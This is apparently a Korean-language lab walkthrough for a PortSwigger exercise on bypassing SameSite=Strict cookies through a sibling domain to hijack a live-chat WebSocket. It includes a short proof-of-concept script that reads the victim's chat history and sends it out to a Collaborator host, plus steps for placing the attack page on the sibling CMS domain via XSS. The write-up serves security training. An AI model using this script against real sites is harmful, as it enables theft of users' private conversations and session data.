# 형제(sibling) 도메인으로 SameSite Strict 우회하기

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

SameSite Strict를 형제(sibling) 도메인에서 우회.

## 풀이

라이브챗 WebSocket 핸드셰이크(`GET /chat`)에 예측 불가 토큰이 없어 CSWSH에 취약하다. 다만 세션 쿠키가 `SameSite=Strict`라 크로스사이트로는 안 붙는다. 같은 "site" 안의 형제 도메인(cms-...)을 발판으로 Strict 제한을 우회한다.

1. 챗에서 메시지를 보내고, WebSocket 히스토리에서 페이지 새로고침 시 브라우저가 `READY`를 보내면 서버가 전체 채팅 기록을 돌려주는 것을 확인한다.
2. CSWSH PoC 스크립트(기록을 Collaborator로 유출):

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send("READY"); };
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR-PAYLOAD.oastify.com', {method:'POST', mode:'no-cors', body:event.data});
};
</script>
```

3. 응답의 `Access-Control-Allow-Origin`이 형제 도메인 `cms-YOUR-LAB-ID.web-security-academy.net`을 노출한다. 이 CMS 쪽에서 XSS 등으로 공격 페이지를 같은 site에 올리면, 그 페이지에서 연 WebSocket에는 `SameSite=Strict` 세션 쿠키가 함께 전송된다.
4. 그 결과 피해자 세션의 채팅 기록이 Collaborator로 유출된다.

## 포인트

- `SameSite=Strict`는 "cross-site"만 막는다. 같은 등록 도메인의 형제 서브도메인은 "same-site"라 쿠키가 붙는다.
- 토큰 없는 WS 핸드셰이크 → CSWSH, 여기에 same-site 발판을 더해 Strict 쿠키 제한을 우회.
